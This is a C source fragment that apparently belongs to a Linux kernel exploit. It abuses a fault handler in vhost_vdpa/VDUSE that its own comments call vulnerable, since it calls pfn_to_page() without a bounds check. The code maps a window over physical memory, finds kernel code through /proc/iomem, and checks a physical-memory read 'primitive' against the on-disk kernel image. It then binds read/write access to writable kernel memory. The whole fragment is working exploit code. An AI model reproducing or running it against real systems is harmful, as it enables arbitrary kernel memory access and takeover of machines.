     * addresses we want to name must lie inside a shared file mapping. One
     * window covering all of physical memory is enough. */
    /* The vulnerable fault handler calls pfn_to_page() with no bounds check,
     * so the window must not name an address past the end of physical RAM. */
    int saved_errno = 0;
    bool window_ok = false;
    st->window_size = highest_ram_end() + (1ULL << 20);
    st->window_size &= ~((1ULL << 30) - 1);
    if (!st->window_size) st->window_size = 64ULL << 30;
    st->window_fd = memfd_create("lmm-window", 0);
    if (st->window_fd >= 0 && ftruncate(st->window_fd, (off_t)st->window_size) == 0) {
        /* vhost_vdpa_va_map() derives the frame from the *userspace address*
         * of uaddr, so the window must be resident at the very address it is
         * meant to name. Reserve that range and map onto it. */
    st->window = mmap((void *)(uintptr_t)LMM_VDUSE_WINDOW_VA,
                          st->window_size, PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_NORESERVE | MAP_FIXED_NOREPLACE,
                          st->window_fd, 0);
        /* A window based at address zero returns NULL, which is a valid
         * mapping, so only MAP_FAILED counts as an error. */
        if (st->window == MAP_FAILED) {
            saved_errno = errno;
            st->window = NULL;
            errno = saved_errno;
        } else {
            window_ok = true;
        }
    }
    if (st->window_fd < 0) {
        say("could not create the window file (%s)", strerror(errno));
    } else if (!window_ok) {
        say("could not place the address window at 0x%llx (%s)",
            (unsigned long long)LMM_VDUSE_WINDOW_VA, strerror(errno));
    }
    if (!window_ok) {
        lmm_vduse_release();
        return -ENOMEM;
    }
    ok("bound %s to vhost_vdpa", st->name);
    st->window_va = (uint64_t)(uintptr_t)st->window;
    ok("address window covers 0x%llx..0x%llx",
       (unsigned long long)st->window_va,
       (unsigned long long)(st->window_va + st->window_size));

    /* Remember where the kernel image lives so the probe below has a target
     * whose expected contents are known from the on-disk image. */
    {
        FILE *iomem = fopen("/proc/iomem", "r");
        char line[256];

        while (iomem && fgets(line, sizeof line, iomem)) {
            char *colon = strchr(line, ':');

            if (!colon) continue;
            if (strncmp(colon + 1, " Kernel code", 12) != 0) continue;
            if (sscanf(line, " %lx-", &st->probe_at) == 1) break;
        }
        if (iomem) fclose(iomem);
    }

    /* Rather than installing one entry for all of physical memory, which pins
     * millions of struct pages and makes every unmap scan them, install a
     * single-page entry on demand. */

    /* Confirm the primitive really returns the frame we name, by reading a
     * spot in the on-disk image whose contents are known. */
    if (getenv("LMM_PROBE") && st->probe_at) {
        unsigned char back[8] = {0};
        unsigned char want[8] = {0};
        FILE *verify = fopen(kernel_image, "rb");

        if (verify) {
            if (fseek(verify, (long)0x200000, SEEK_SET) == 0)
                if (fread(want, 1, sizeof want, verify) != sizeof want) {}
            fclose(verify);
        }
        if (read_physical(st, st->probe_at, back, sizeof back) == 0)
            fprintf(stderr, "[probe] pa=0x%llx got=%02x%02x%02x%02x "
                            "want=%02x%02x%02x%02x\n",
                    (unsigned long long)st->probe_at,
                    back[0], back[1], back[2], back[3],
                    want[0], want[1], want[2], want[3]);
        else
            fprintf(stderr, "[probe] read failed\n");
    }

    st->pgdir_shift = 39;
    if (translate_boot(st, kernel_image) < 0) {
        say("could not recover the kernel image mapping");
        lmm_vduse_release();
        return -ENOENT;
    }

    st->ready = true;
    /* Borrow one page of the direct map as the scratch region; it is ordinary
     * writable kernel memory and the primitive reaches it like any other. */
    return lmm_rw_bind(rw, &vduse_ops, st,
                       st->page_offset + (16ULL << 20), 64, LMM_VDUSE_PAGE);
}

#endif
